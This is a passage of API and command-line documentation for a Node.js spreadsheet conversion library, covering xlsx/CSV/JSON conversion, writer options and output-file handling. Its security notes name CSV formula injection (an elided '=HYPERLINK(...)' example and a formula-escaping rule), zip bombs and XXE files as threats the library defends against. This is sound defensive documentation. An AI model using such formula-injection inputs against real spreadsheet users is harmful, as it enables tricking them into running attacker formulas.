**Writers that take data from users.** `csvToXlsx`, `jsonToXlsx` and the functions that take HTML count the cells that they make. The option is `maxCells` for `csvToXlsx` and `jsonToXlsx`, and `maxHtmlCells` for HTML input. At the default of `maxCells`, `csvToXlsx` and `jsonToXlsx` can still use some minutes of CPU time before they stop. A read with `blankRows: true` can also use some minutes. Thus a server sets a lower value.

What the output holds after a limit stops the work:

| Function | File destination | Stream destination |
|---|---|---|
| `xlsxToCsv`, `xlsxToJson`, `xlsToXlsx`, `csvToXlsx`, `jsonToXlsx` | An old file at the path does not change. Without an old file, there is no file. | The function destroys the stream with the error. |
| `createXlsxWriter`, `createStreamProcessor`, a template writer | The same. | The writer destroys the stream with the error. |
| `convert`, `convertToFile`, `convertStream` | The same. | |

The bytes that already went to a stream stay there. The reader of the stream must treat the error as a failed result.

**Size of the JSON output.** `xlsxToJson` writes the column names again in each object. A small file with long column names can thus make a very large JSON file. `maxOutputBytes` stops it. For files from users, also use `rows: 'arrays'`. It writes the column names one time. The command option is `--arrays`.

```ts
await xlsxToJson(upload, response, { ...limits, maxOutputBytes: 1024 * 1024 * 1024, rows: 'arrays' })
```

- A `Readable` goes to a temporary file in `os.tmpdir()`. The copy uses disk, not memory. For a file with a password, the copy holds the encrypted bytes. `maxSourceBytes` stops the copy with `LIMIT`. The reader removes the file.
- The reader options stop a zip bomb, a file that repeats one long string in many cells, and a file that makes many cell slots. See [Read options](#read-options) for each one.
- The text limit and the cell limit count all `rows()` calls of one open workbook. A program that reads one large workbook many times can reach a default.
- `maxTextChars` counts each text one time for each cell. It does not count the keys that JSON output repeats in each object. `maxOutputBytes` stops that.
- The command line uses the same defaults. It has the options `--max-source-bytes`, `--max-uncompressed-bytes`, `--max-text-chars`, `--max-cells` and `--max-output-bytes`. See [Command line options](#command-line-options).
- **Safety of the text formats.** The reader never opens any other file and never opens a network connection. It has no DTD and no entity table. A billion laughs file and an XXE file with `file://` or `http://` end with `BAD_XML`. 100,000 nested `<div>` tags, a 50 MB `data:` URI and 1,000,000 tiny cells read with flat memory. The tests and the limits are in [Memory of the reader for text formats](#memory-of-the-reader-for-html-spreadsheetml-and-tab-separated-text). A fuzz test (`test/text-fuzz.test.ts`) mutates the fixtures with a fixed seed. Set `TEXT_FUZZ_ITERATIONS` for a longer run.
- A formula that you read from a file and write again is a live formula. Check it first. See [Formulas from a file you do not trust](#formulas-from-a-file-you-do-not-trust).
- **CSV injection.** Use `escapeFormulas` when people open the CSV in a spreadsheet program and the text comes from users. See [From .xlsx to CSV](#from-xlsx-to-csv).
- A text that starts with `=` is always text in `csvToXlsx` and `jsonToXlsx`. A plain object in `writeObjects`, for example `{ formula: 'SUM(A1:A9)' }`, becomes JSON text. Thus data from your users cannot put a formula into the file.

### Convert files

Four functions convert between `.xlsx` and CSV or JSON, and a fifth converts an `.xls` file, or any other file that the reader opens, to `.xlsx`. They stream. Memory does not grow with the number of rows, each input buffer has a hard limit, and a slow destination slows the source.

```ts
import { xlsxToCsv, xlsxToJson, csvToXlsx, jsonToXlsx, xlsToXlsx } from '@faber-eng/xlsx-tools'

await xlsxToCsv('orders.xlsx', 'orders.csv', { sheet: 'Orders', bom: true })
await xlsxToJson('orders.xlsx', response, { format: 'ndjson' })
await csvToXlsx(request, 'orders.xlsx', { sheetOverflow: 'newSheet' })
await jsonToXlsx('orders.json', 'orders.xlsx')
await xlsToXlsx('old-orders.xls', 'orders.xlsx')
```

The signatures:

```ts
xlsxToCsv(source: XlsxSource, destination: string | Writable, options?: XlsxToCsvOptions): Promise<{ rows: number, sheet: string }>
xlsxToJson(source: XlsxSource, destination: string | Writable, options?: XlsxToJsonOptions): Promise<{ rows: number, sheet: string }>
csvToXlsx(source: XlsxSource, destination: string | Writable, options?: CsvToXlsxOptions): Promise<XlsxWriteResult>
jsonToXlsx(source: XlsxSource, destination: string | Writable, options?: JsonToXlsxOptions): Promise<XlsxWriteResult>
xlsToXlsx(source: XlsxSource, destination: string | Writable, options?: XlsToXlsxOptions): Promise<XlsxWriteResult>
```

`xlsxToCsv` and `xlsxToJson` also read `.xls` files, `.ods` files, HTML tables, SpreadsheetML 2003 files and tab-separated text. The reader finds the format from the first bytes. They take the read option `types`. `sheet` in the result is the name of the sheet that the function read. Without the `sheet` option, this is the first worksheet, also when a chart sheet comes first.

`source` is a file path, a `Buffer`, a `Uint8Array` or a `Readable`. `destination` is a file path or a `Writable`. With a `Writable`, the functions wait for `drain` and then end the stream. On an error, an existing output file does not change, and a stream gets the error. See [The output file](#the-output-file).

**The output cannot be the input file.** When both paths are the same file, the function throws `ConvertError` with the code `BAD_OPTION` and does not change the file. It also finds a link to the file and a different spelling of the path. Write to a new file. When the new file is complete, rename it to the old name if necessary. The function also does this check for an input from `fs.createReadStream` and for a file on standard input. It cannot do it for a `Writable` output or for another `Readable`. For these, make sure that the files are different.

The option tables are in [Conversion options](#conversion-options).

#### From .xlsx to CSV

- A field has quotes when it contains the delimiter, `"`, CR or LF, or has a space at the start or at the end. A `"` becomes `""`.
- A number is the text of `String(number)`. A boolean is `TRUE` or `FALSE`. An empty cell is empty. A date is `YYYY-MM-DD` when the time is 00:00:00.000, and `YYYY-MM-DD HH:MM:SS` when it is not. Milliseconds follow (`.mmm`) only when they are not zero. The time zone is `dateTimeZone` (`'local'` by default). With `dates: false`, a date cell gives its serial number.
- Each row has its own number of fields. The reader gives no trailing empty cells, so a row can have fewer fields than the header. A CSV file allows this. To pad the rows, a function must look ahead, and memory would grow.
- A row that is missing in the file is not written. With `blankRows: true` it is an empty line.
- **Use `escapeFormulas` when people open the CSV in a spreadsheet program and the text comes from users.** A program runs a text such as `=HYPERLINK(...)` as a formula (CSV injection). It changes the text, so it is off by default. Numbers are not changed, so `-5` stays `-5`.

#### From .xlsx to JSON

The keys keep the order of the header. A key such as `"2024"` does not move to the front. A date is the same text as in the CSV output. `rows` in the result counts the objects, without the header row.

#### From CSV to .xlsx

- The parser follows RFC 4180: quoted fields, `""`, CR, LF and CRLF line ends, and line ends inside quotes. A character after a closing quote becomes text (`"ab"cd` is `abcd`).
- **Types.** With `types: true`, the writer rules for `detectNumbers` apply: a plain number such as `12`, `-0.5` or `9.99` becomes a number. These stay text, because Excel would change them: `007` (leading zeros), a number with more than 11 digits, `+5`, a number with spaces, `1e5` and `1,234`. A text of the form `YYYY-MM-DD` or `YYYY-MM-DD HH:MM[:SS[.mmm]]` becomes a date, in `dateTimeZone`, when it is a real date from 1900-03-01. A time that ends in `Z` or has an offset (`+05:30`) becomes the UTC date and time. Excel has no time zones, so the file holds the UTC clock time. Only `TRUE` and `FALSE` become booleans.
- A text that starts with `=` is always text, never a formula.
- **Encoding.** `encoding` takes the labels of the [Text encodings](#text-encodings) table, for example `'shift_jis'`, `'windows-1251'` or `'iso-8859-2'`. A UTF-8, UTF-16LE or UTF-16BE byte order mark wins over `encoding`, and the function removes it. `'latin1'` means windows-1252, as in the reader: the byte 0x80 is the euro sign. A multi-byte character can split between two blocks of the file, and the decoder handles it. A label that the function does not know is a `ConvertError` with the code `BAD_OPTION`.

```ts
await csvToXlsx('orders-kr.csv', 'orders.xlsx', { encoding: 'euc-kr' })
```

#### From JSON to .xlsx

- The input is UTF-8. A scanner finds each top-level object. `JSON.parse` reads only that object.
- The columns come from the first object, in the order of its text. A later object with a key that the first object does not have causes `ConvertError` with the code `UNKNOWN_KEY` and the object number. Thus no value is lost without a message. When the objects differ, set `objectColumns`, or set `extraKeys: 'ignore'` (CLI: `--extra-keys ignore`).
- A nested object or array becomes JSON text in its cell. A text that starts with `=` is always text.
- The header row is bold and frozen, as for CSV.

#### From .xls to .xlsx

`xlsToXlsx` copies the values of one sheet to a new `.xlsx` file. Use it to upgrade old files, and to turn the HTML, XML and text files with an `.xls` name into real `.xlsx` files. It reads every format that `openWorkbook` reads.

- The function copies text, numbers, true/false and dates. It copies no formulas, styles, merged cells, charts or other sheets. A formula gives its saved result.
- An error value such as `#DIV/0!` becomes text.
- A row that is missing in the source stays missing. The row numbers do not change. The new file has no XML for a missing row or an empty cell, so its size follows the number of cells in the source.
- A date before 1900-03-01, and a time without a date, become text such as `1899-12-30 12:00:00`. The writer cannot store them as a date.
- The option `sourcePassword` opens a source that has a password. **The new file does not get this password.** Give `outputPassword` to protect the new file.
- The new sheet has the name of the source sheet, unless you set `sheetName`. A sheet of an HTML file is `Table1`, `Table2` and so on. A sheet name that `.xlsx` cannot hold causes `BAD_XLS` (for `.xls`) or `BAD_XML` (for SpreadsheetML). Set `sheetName` to fix it.
- The first row is the header row. It is bold and frozen. Set `header: false` to turn this off.
- `sheetOverflow: 'newSheet'` works as in `csvToXlsx`. An `.xls` sheet has 65,536 rows, so a sheet is full only when you set a smaller `maxRows`.

### Command line

The package has a command, `xlsx-tools`. It needs Node.js 22 or later, or Bun. It has no dependency.

```sh
npx @faber-eng/xlsx-tools convert orders.xlsx orders.csv
bunx @faber-eng/xlsx-tools convert orders.xlsx orders.csv
pnpm dlx @faber-eng/xlsx-tools convert orders.xlsx orders.csv
yarn dlx @faber-eng/xlsx-tools convert orders.xlsx orders.csv
xlsx-tools convert orders.csv orders.xlsx
xlsx-tools convert big.xlsx - --to ndjson | head
xlsx-tools convert old.xls new.xlsx
xlsx-tools convert bank-statement.xls bank.csv --sheet Table2
xlsx-tools sheets orders.xlsx
```

- `convert <input> <output>` takes the formats from the extensions: `.xlsx`, `.xls`, `.ods`, `.ots`, `.htm`, `.html`, `.xml`, `.csv`, `.tsv` (the delimiter is a tab), `.json`, `.ndjson` and `.jsonl`. The tool does not take `.txt`, because it is not clear: use `--from xls` for a tab-separated `.txt` file. `-` is standard input or output. Then you must set `--from` or `--to`. You can convert a workbook file (`.xlsx`, `.xls`, `.ods`, HTML, SpreadsheetML or tab-separated text) to CSV or JSON, CSV or JSON to `.xlsx`, and a workbook file to `.xlsx`. The tool finds the format of a workbook file from its first bytes, so `--from xlsx` also works for an `.xls` file. The tool does not write `.xls`, `.ods`, HTML or XML files. CSV to JSON is not supported: convert to `.xlsx` first.
- `sheets <input>` prints one line for each sheet: the index, the name, the state and the type, separated by tabs.
- `--help` and `--version`.

For a file with a password, `convert` and `sheets` take the password from a file or from a variable:

```sh
xlsx-tools convert salary.xlsx salary.csv --password-file password.txt
XLSX_TOOLS_PASSWORD="$(cat password.txt)" xlsx-tools sheets salary.xlsx
```

- `--password-file <file>` takes the first line of a UTF-8 file. The file has 4,096 bytes at most.
- The variable `XLSX_TOOLS_PASSWORD` applies when there is no `--password-file`.
- There is no `--password` option, because other users of the computer can see the arguments of a process.

To write an `.xlsx` output with a password, `convert` takes it from a second file or variable:

```sh
xlsx-tools convert salary.csv salary.xlsx --output-password-file password.txt
XLSX_TOOLS_OUTPUT_PASSWORD="$(cat password.txt)" xlsx-tools convert old.xls new.xlsx
```

- `--output-password-file <file>` takes the first line of a UTF-8 file. The file has 4,096 bytes at most.
- The variable `XLSX_TOOLS_OUTPUT_PASSWORD` applies when there is no `--output-password-file`.
- An empty variable is an error. It does not give a plain file.
- A CSV or JSON output cannot have a password. With the option or the variable set, the command fails and writes nothing.
- Without the option and the variable, **the output has no password,** also when the input has one.

The options and the exit codes are in [Command line options](#command-line-options).

## Reference

### API

| Export | Kind | What it does | Link |
|---|---|---|---|
| `createXlsxWriter` | Function | Makes a writer for one `.xlsx` file. It writes HTML, rows or objects in parts. | [createXlsxWriter](#createxlsxwriteroutput-options) |
| `richText`, `RichTextRun`, `RichTextValue` | Function, type, type | Make a cell with parts of a text that have their own format. | [Rich text](#rich-text) |
| `comment`, `CommentNote`, `CommentValue` | Function, type, type | Put a note on the value of a cell. | [Comments](#comments) |
| `convert`, `convertToFile`, `convertToBuffer`, `convertStream` | Function | Write a small HTML table to a file or a `Buffer`. | [Functions for small tables](#functions-for-small-tables) |
| `createStreamProcessor` | Function | The batch API of version 0.4. Old API. | [createStreamProcessor](#createstreamprocessoroutputpath-options) |
| `html`, `escapeHtml`, `HtmlFragment` | Function, function, class | A template function that escapes values, a function that escapes one value, and the type of an `html` result. | [html and escapeHtml](#html-and-escapehtmlvalue) |
| `formula`, `link`, `image` | Function | Make the values of a formula, a link and a picture for `writeObjects`. | [Write objects](#write-objects) |
| `FormulaValue` | Class | A formula cell that the reader gives with `formulas: true`. | [Read formulas](#read-formulas) |
| `readRows`, `readObjects`, `openWorkbook` | Function | Read a workbook file row by row. | [Read files](#read-files) |
| `ReadStream`, `ToArrayOptions` | Type | The result of `readRows`, `readObjects`, `workbook.rows()` and `workbook.objects()`. It is async-iterable and has `toArray({ maxRows })`. | [Collect a small sheet with toArray](#collect-a-small-sheet-with-toarray) |
| `xlsxToCsv`, `xlsxToJson`, `csvToXlsx`, `jsonToXlsx`, `xlsToXlsx` | Function | Convert files with streams. | [Convert files](#convert-files) |
| `createCsvWriter` | Function | Makes a writer for one CSV file. It writes rows in parts. | [createCsvWriter](#createcsvwriteroutput-options) |
| `openTemplate`, `XlsxTemplate`, `TemplateWriter`, `TemplateAreaWriter` | Function, class, type | Open a template and write rows into its marked area. | [openTemplate](#opentemplatesource-options) |
| `XlsxReadError`, `ConvertError`, `ImageError`, `ChartError`, `TemplateError`, `SheetRowLimitError`, `WorkbookLimitError` | Class | The errors of the library. | [Errors](#errors) |
| `EXCEL_MAX_ROWS` | Constant | 1,048,576, the number of rows in one sheet. | [Limits](#limits) |
| `XlsxTools` (default export), `TableToXlsx` | Class | The class with the functions for small tables. `TableToXlsx` is the old name. | [Other ways to import](#other-ways-to-import) |

### The output file

**Private reports: read this first.** The new file can give more people access than the old file. Access lists are the cause. On Windows, the new file gets the access list of the folder, not the list of the old file. On Linux and macOS, the library does not see access lists. The new file gets the mode of the old file, and it can get the default list of the folder. If you limit who can read the report, limit the folder. Or write directly into the old file with a stream: `createXlsxWriter(fs.createWriteStream(path))`. A failed export then destroys the old file.

This section applies to each function that writes to a path: the writers, the conversions, the `convert` functions, the templates and the command line.

The library makes a temporary file in the folder of the output. At the end it renames this file over the output. Thus a failed export keeps the old file, and a half file is never at the path.

- **Disk space.** The old and the new file exist at the same time.
- **Time for each file.** When an old file exists, the library waits before the rename until the disk has the new file. Thus a power failure does not leave an empty file in place of the old one. The wait is short for one report, but a program that replaces hundreds of small files is slower. In our test, each file with 2,000 rows took approximately 68 ms, and 28 ms in 0.29.1. Your disk can be faster or slower. A path with no old file has no wait. If you do not need the old file after a failure, pass `fs.createWriteStream(path)`: there is no wait.
- **Mode and owner (Linux and macOS).** The new file gets the mode, the group and the owner of the old file. Only root can keep the owner of a different user. When the group or the owner cannot stay, the writer makes the mode smaller, so nobody gets more access from the mode.
- **Windows.** When another program has the old file open, the library tries for 2 seconds. Then `end()` fails, and the old file stays.
- **Links.** A symbolic link stays, and the file behind it is new. The other name of a hard link keeps the old bytes.
- **A stream that closes without an event.** The writer waits for `drain`, `error` or `close` of a slow output stream. A stream with `emitClose: false` that other code destroys without an error sends none of them. Call `abort()` to end the wait.
- **Files that stay.** When somebody stops the process (`process.exit()`, Ctrl+C, a kill), a temporary file stays in the folder. Its name is `.xlsx-tools-<16 hex characters>.tmp`. The library does not remove old ones, because another process can own them. Call `abort()` in your handler for Ctrl+C. An export with a password can also leave a folder `xlsx-tools-encrypt-*` in `tempDir`. It holds encrypted bytes only, and its key is gone with the process.
- **Programs that watch the folder.** They see the temporary file and then a rename. They do not see a file that grows.
- **Power failure.** After a power failure, the old file can still be at the path, also when `end()` reported success. When there was no old file, the new file can be empty or incomplete.
- **Extended attributes.** The new file does not keep them.

The library checks the output when it opens it. In these cases it fails and changes nothing:

| Case | Code | What to do |
|---|---|---|
| The user cannot make a file in the folder of the output | `EACCES` or `EPERM` | Use a different folder, or a stream. |
| The output is one file that a container mounts | `EBUSY` | Mount its folder, or use a stream. |
| The folder has the sticky bit (such as `/tmp`), and the file belongs to a different user | `EPERM` | Use a different folder, or a stream. |
| The old file is read-only | `EACCES` or `EPERM` | Change its mode, or use a different file. |
| The output is a link of a different user in a folder such as `/tmp` | `EACCES` | Use the path of the file. |

A device or a pipe, such as `/dev/null`, gets the bytes directly.

`createXlsxWriter` and `createCsvWriter` open the output at once, so they throw these errors. `createStreamProcessor` opens it in `writeHeader`. A template writer and a conversion open it at the first write.

### `createXlsxWriter(output, options?)`

Makes a writer for one `.xlsx` file. Use it for large tables. The file can have more than one sheet.

`output` is one of these:

- A file path, for example `'report.xlsx'`.
- A Node.js `Writable` stream, for example an HTTP response or an S3 upload stream.

The writer opens the output at once. Always call `end()` or `abort()`. An old file at a path stays until `end()` completes. See [The output file](#the-output-file).

| Option | Default | What it does |
|---|---|---|
| `sheetName` | `"Sheet1"` | The name of the first sheet. Use 1 to 31 characters, without `[ ] : * ? / \`. |
| `sheetState` | `'visible'` | The state of the first sheet: `'visible'`, `'hidden'` or `'veryHidden'`. The same values as `state` in `addSheet` and in `sheets` of the reader. |
| `columnWidths` | none | The width of each column of the first sheet, in characters, from column A. For example `[8, 40]`. Each width is more than 0 and not more than 255. With this option, the writer does not calculate the widths and does not hold back rows. Columns after the last width get the Excel default width. |
| `columns`, `freezeRows`, `autoFilter`, `maxRowHeight`, `protection`, `conditionalFormats` | none | See [Sheet layout options](#sheet-layout-options). |
| `autoWidth`, `maxColumnWidth` | unset, `50` | See [Sheet layout options](#sheet-layout-options) and [Column widths](#column-widths). |
| `widthSampleRows` | `1000` | The number of rows that set the column widths, when you do not set `columnWidths`. The writer also stops holding rows at the cell and character limits of the sample. See [Limits](#limits). |
| `expectedRows` | none | The number of data rows that you expect in the first sheet. If the rows do not fit in one sheet, the writer stops before it writes data. |
| `maxRows` | `1048576` | The maximum number of rows in each sheet. Use a small number to test the limit. |
| `maxHtmlCells` | `500000000` | The limit for the cells that the writer makes from HTML input (`writeHeader` with HTML and `writeChunk`), over all sheets. It counts the cells of `colspan`, `rowspan` and padding. It does not count `writeRows` and `writeObjects`. Past the limit, the writer throws `WorkbookLimitError` with the code `LIMIT`, and an old file at the path does not change. `Infinity` sets no limit. |
| `logger` | none | A function that receives progress messages. The library does not write to the console. |
| `richText` | `false` | `true`: HTML format tags make [rich text](#rich-text) in a cell. |
| `backgroundCompression` | `false` | `true`: compress in a zlib stream in the thread pool, so the event loop stays free. See [Compression and the event loop](#compression-and-the-event-loop). |
| `detectNumbers` | `false` | Converts plain number text such as `1234.5` in body cells to numbers. Text with a leading zero (`007`) or more than 11 digits, for example a phone number, stays text. See [Numbers and dates](#numbers-and-dates). |
| `dateTimeZone` | `"local"` | The time zone for a `Date` object. Use `"utc"` to keep UTC times. Date text with `Z` or an offset always gives the UTC time, and this option has no effect on it. |
| `tempDir` | the temporary folder of the system | The folder for the temporary files. Without a password, the writer makes no temporary file for a workbook without pictures. |
| `password` | none | The password to open the file. See [Write a file with a password](#write-a-file-with-a-password). |
| `resolveImage` | none | A function that gives the source for an HTML `<img>` that is not a `data:` URI. It gets the `src`. It returns a source, or nothing to skip the image. See [HTML images](#html-images). |
| `onImageError` | `'skip'` | `'skip'` skips a bad image. `'error'` stops the export with an `ImageError`. |
| `maxImageBytes` | see [Limits](#limits) | The size of one image. The writer checks the length of a `data:` URI before it decodes the URI. |
| `maxImages` | see [Limits](#limits) | The pictures in the workbook, with the skipped pictures. |
| `maxImageFiles` | see [Limits](#limits) | The different images in the workbook. |
| `maxImageTotalBytes` | see [Limits](#limits) | The bytes of the different images. |

`password`, `detectNumbers`, `dateTimeZone`, `autoWidth` and `maxColumnWidth` also work in `convert`, `convertToFile`, `convertToBuffer`, `convertStream` and `createStreamProcessor`. These functions have no fixed widths, so `autoWidth: true` is the same as no value.

| Method or property | What it does |
|---|---|
| `writeHeader(html)` | Writes the header rows of the open sheet. Call it one time for each sheet, before the data rows. |
| `writeChunk(html)` | Writes data rows. The HTML contains `<tr>` elements. |
| `writeRows(rows)` | Writes data rows as objects: `{ cells: [{ value, type, colspan, rowspan, style }] }`. Use it only if you do not have HTML. See [Cell input](#cell-input-writerows). |
| `writeObjects(objects, columns?)` | Writes one object for each row. See [Write objects](#write-objects). |
| `addSheet(name, options?)` | Completes the open sheet and starts a new sheet. See [More than one sheet](#more-than-one-sheet). |
| `addImage(source, options)` | Puts a picture on the open sheet. See [Pictures](#pictures). |
| `addChart(options)` | Puts a chart on the open sheet. See [Charts](#charts). |
| `end()` | Completes the file. Returns `{ rows, sheets }`. `rows` is the number of rows in all sheets. `sheets` gives the name and the number of rows of each sheet, in tab order. With pictures, the result also has `images` and `skippedImages`. |
| `abort(error?)` | Stops the export. An old file at the path does not change. A stream gets `error`. The reader of the stream gets the error, not a complete file. |
| `rowCount` | The number of rows in the open sheet, with the header. |
| `remainingRows` | The number of rows that the open sheet can still hold. |

Each write method returns a promise. Always use `await`. See [Write a large table](#write-a-large-table) for the note about streams.

#### `addSheet(name, options?)`

Completes the open sheet and starts a new sheet. See [More than one sheet](#more-than-one-sheet).

| Option | Default | What it does |
|---|---|---|
| `position` | after the last tab | The tab position, from 0. `0` puts the tab first. |
| `state` | `'visible'` | `'visible'`, `'hidden'` or `'veryHidden'`. At least one sheet must stay visible. Another value is an `Error`. |
| `columnWidths`, `columns`, `freezeRows`, `autoFilter`, `maxRowHeight`, `autoWidth`, `maxColumnWidth`, `protection`, `conditionalFormats` | none | The layout of this sheet. See [Sheet layout](#sheet-layout). |
| `expectedRows` | none | The number of data rows that you expect in this sheet. If the rows do not fit, the export stops. |

#### Sheet layout options

These options work in `createXlsxWriter` for the first sheet, and in `addSheet` for a new sheet. See [Sheet layout](#sheet-layout).

| Option | Default | What it does |
|---|---|---|
| `columns` | none | Settings for each column, from column A. `width` is the width in characters, from more than 0 to 255. `wrap: false` keeps the text on one line, and the text does not make the row higher. `verticalAlign` is `top`, `center` or `bottom`. `locked: false` unlocks the cells of the column on a protected sheet. Use `undefined` for a column without settings. |
| `columnWidths` | none | The width of each column, from column A. A `width` in `columns` replaces the same entry. |
| `freezeRows` | `0` | The number of top rows that stay on the screen when you scroll. Use the number of header rows. |
| `autoFilter` | `false` | Adds filter buttons to the last header row. The filter covers all columns and all rows of the sheet. |
| `maxRowHeight` | `409.5` | The maximum row height in points, from 15 to 409.5. |
| `autoWidth` | unset | Unset: the writer calculates the width of each column, unless you set fixed widths. `false`: the writer calculates no width and holds back no rows. Fixed widths are still written. `true` with fixed widths: the writer writes the fixed widths. It calculates the other columns. A value that is not `true` or `false` is an error. |
| `maxColumnWidth` | `50` | The largest calculated width, in characters, from 1 to 255. It does not change fixed widths. A value below 10 also sets the minimum width. Another value is an error. |
| `protection` | none | `true`, or `{ password, allow }`. Sheet protection is not security. It stops an accident. Each person can remove it, and each program can read the cells. To protect the content, use `password`. See [Protect a sheet](#protect-a-sheet). |
| `conditionalFormats` | none | A list of 1,000 rules at most: cell value rules, color scales and data bars. See [Conditional formats](#conditional-formats). |

#### Cell input (`writeRows`)

| Field | Meaning |
|---|---|
| `value` | The value: `string`, `number`, `boolean`, `Date`, `null`, a `FormulaValue`, a [`richText`](#rich-text) value, or a [`comment`](#comments) value. A `FormulaValue` writes a live formula with its saved result. Use it without `formula`. |
| `type` | The type of the value. In a header row, the type applies to the column. See [Numbers and dates](#numbers-and-dates). |
| `colspan`, `rowspan` | The number of columns and rows to merge. See [Merged cells](#merged-cells). |
| `style` | The style of the cell, for example `{ numberFormat: '#,##0.00' }`. See [Styles](#styles). `verticalAlign` must be `top`, `center` or `bottom`. Another value is an `Error`. `locked: false` unlocks the cell on a protected sheet. |
| `formula` | An Excel formula, with or without the leading `=`. `value` is the saved result. |
| `link` | A link target: `http`, `https`, `mailto`, `ftp`, `file`, or `#Sheet2!A1` for a cell. |
| `list` | In a header cell: the items of a dropdown list for the data rows of the column. |
| `listFormula` | In a header cell: a formula for the items of the dropdown list, for example `'Units'!$A$2:$A$9`. The writer keeps it as it is. |
| `listLastRow` | In a header cell with `list` or `listFormula`: the last row of the dropdown range. It has 1,048,576 at most. |
| `image` | `{ source, width, height, alt }`. A picture over the cell. The cell keeps its value. |

- A cell with `value: undefined` or without `value` is empty, as with `null`. TypeScript still asks for a value, so write `value: row.name ?? null` there.
- A plain object, an array, a `bigint` and an object of a class become text, as in [`writeObjects`](#write-objects). In TypeScript, these values are type errors. Use a text there.
- A cell that is not an object is a `TypeError`. Write `{ value: 'Name' }` and not `'Name'`.
- A row without `cells` is a `TypeError`. A cell without `value` that has a field with a wrong name is also a `TypeError`.
- A function, a symbol, `link()` or `image()` as the value is a `TypeError`. For a link or a picture, use the fields `link` and `image`.

#### `html` and `escapeHtml(value)`

`html` is a template function. Put it before a template string: `` html`<td>${value}</td>` ``.

- It escapes each `${value}`.
- An `html` result in a `${value}` goes in without escaping. An array of `html` results also goes in without escaping.
- Each method that accepts HTML also accepts an `html` result.

`escapeHtml(value)` escapes one value. `null`, `undefined` and `false` give an empty string.

#### Functions for small tables

These functions read the full HTML string into memory. Use them for small tables.

| Function | Returns |
|---|---|
| `convert(html, outputPath?, options?)` | The path. If you do not give a path, it returns a `Buffer`. |
| `convertToFile(html, outputPath, options?)` | The path. |
| `convertToBuffer(html, options?)` | A `Buffer`. |
| `convertStream(html, outputPath?, options?)` | The same as `convert`. It also calls your progress functions. |

All `<table>` elements in the HTML go into one sheet. `convert` and `createStreamProcessor` write one sheet. Use `createXlsxWriter` for more sheets.

#### `createStreamProcessor(outputPath?, options?)`

Old API. Use `createXlsxWriter` for new code.

This is the API for batches from version 0.4. It continues to work.

```ts
const processor = createStreamProcessor('report.xlsx', { onChunk: (chunk, rows) => {} })
processor.writeHeader(headerHtml)
processor.writeChunk(rowsHtml)
await processor.finalize()
```

- The write methods do not return promises.
- With a file path, the processor writes each batch to the file at once. Memory use stays low.
- Without a file path, `finalize()` returns a `Buffer` with the full file in memory.
- If your data source fails, call `await processor.abort(error)`. An old file at the path does not change.

Options: `chunkSize`, `onChunk(chunkNumber, rows)`, `onComplete(totalRows, outputPath)`, `onError(error)`, `logger(message)`, `detectNumbers`, `dateTimeZone`, `autoWidth`, `maxColumnWidth`, `maxHtmlCells`, `richText`, `password`.

The `options` of `convert`, `convertToFile` and `convertToBuffer` are `detectNumbers`, `dateTimeZone`, `autoWidth`, `maxColumnWidth`, `maxHtmlCells`, `richText` and `password`. `convert` and `convertToFile` also take `backgroundCompression` when the output is a file.

`maxHtmlCells` (default 500,000,000) is the limit for the cells of the sheet, with the cells of `colspan`, `rowspan` and padding. `convert`, `convertToFile` and `convertToBuffer` then throw an `Error` with the code `LIMIT`. Its `cause` is a `WorkbookLimitError`. They stop before they open the output file. `createStreamProcessor` throws the `WorkbookLimitError` itself, and an old file at the path does not change.

#### Other ways to import

```ts
import XlsxTools from '@faber-eng/xlsx-tools'
await XlsxTools.convert(html, 'report.xlsx')
```

#### `addChart(options)`

| Option | Meaning |
|---|---|
| `type` | `'column'`, `'bar'`, `'line'` or `'pie'`. |
| `grouping` | `'clustered'` (default) or `'stacked'`. Only for `column` and `bar`. |
| `cell` | The cell of the top left corner, for example `'F2'`. |
| `width`, `height` | The size in CSS pixels, from 1 to 65,535. The default is 480 by 288. |
| `offsetX`, `offsetY` | The distance from the top left corner of the cell, in pixels. |
| `dataSheet` | The sheet that holds the data. The default is the open sheet. |
| `categories` | The category labels. Use the same forms as `values`. |
| `series` | The series. Each one has `values`, and optional `name` and `color`. |
| `title`, `xAxisTitle`, `yAxisTitle` | Texts of 255 characters at most. `xAxisTitle` is for the category axis. |
| `legend` | `'right'` (default), `'bottom'`, `'top'`, `'left'` or `'none'`. |
| `dataLabels` | `true` or `'value'` shows the values. `'percent'` shows percentages, and is only for `pie`. |
| `numberFormat` | The number format of the value axis. A pie chart uses it for the labels. |
| `gridlines` | Major gridlines of the value axis. The default is `true`. |
| `markers` | Markers on a `line` chart. The default is `true`. |

#### `addImage(source, options)` and `image(source, options)`

`image(source, options)` makes a picture value for a cell. `addImage` puts a picture with a fixed size on the sheet.

| Option | Meaning |
|---|---|
| `cell` | The cell of the top left corner. For `addImage` only. |
| `width`, `height` | The size in CSS pixels at 96 DPI. See [Size and position](#size-and-position). |
| `offsetX`, `offsetY` | The distance from the top left corner of the cell, in pixels. For `addImage` only. |
| `alt` | The alternative text of the picture. |

### `createCsvWriter(output, options?)`

```ts
createCsvWriter(output: string | Writable, options?: CsvWriterOptions): CsvWriter
```

`output` is a file path or a `Writable`. The writer opens the output at once. An old file at a path stays until `end()` completes. See [The output file](#the-output-file).

| Option | Default | Meaning |
|---|---|---|
| `delimiter` | `,` | One character. It cannot be `"`, CR or LF. A bad value is a `ConvertError` with the code `BAD_OPTION`. |
| `bom` | `true` | Writes the UTF-8 byte order mark first, so that Excel opens the file as UTF-8. |
| `escapeFormulas` | `true` | Puts a `'` before a text that starts with `=`, `+`, `-`, `@`, a tab or a CR. Numbers are not changed. |
| `lineEnding` | `'\r\n'` | `'\r\n'` (RFC 4180) or `'\n'`. Any other value is a `ConvertError` with the code `BAD_OPTION`. |
| `dateTimeZone` | `'local'` | `'local'` or `'utc'`. The time zone that gives the date and the time of a `Date`. |

The methods:

| Method | What it does |
|---|---|
| `addRow(values)` | Writes one row. The values are `string`, `number`, `bigint`, `boolean`, `Date`, `null` or `undefined`. |
| `addRows(rows)` | Writes the rows of an array, in order. |
| `end()` | Completes the file. Returns `{ rows, bytes }`. `bytes` counts the byte order mark. |
| `abort(error?)` | Stops the export. An old file at the path does not change. A stream gets `error`. |
| `rowCount` | The number of rows that the writer wrote so far. |

### `openTemplate(source, options?)`

Opens a template and checks it. Returns a `Promise<XlsxTemplate>`. The `source` is a path, a `Buffer`, a `Uint8Array` or a `Readable`, as for `openWorkbook`. A `.xlsx` or `.xltx` file works. See [Fill a template](#fill-a-template) for a guide.

| Option | Default | What it does |
|---|---|---|
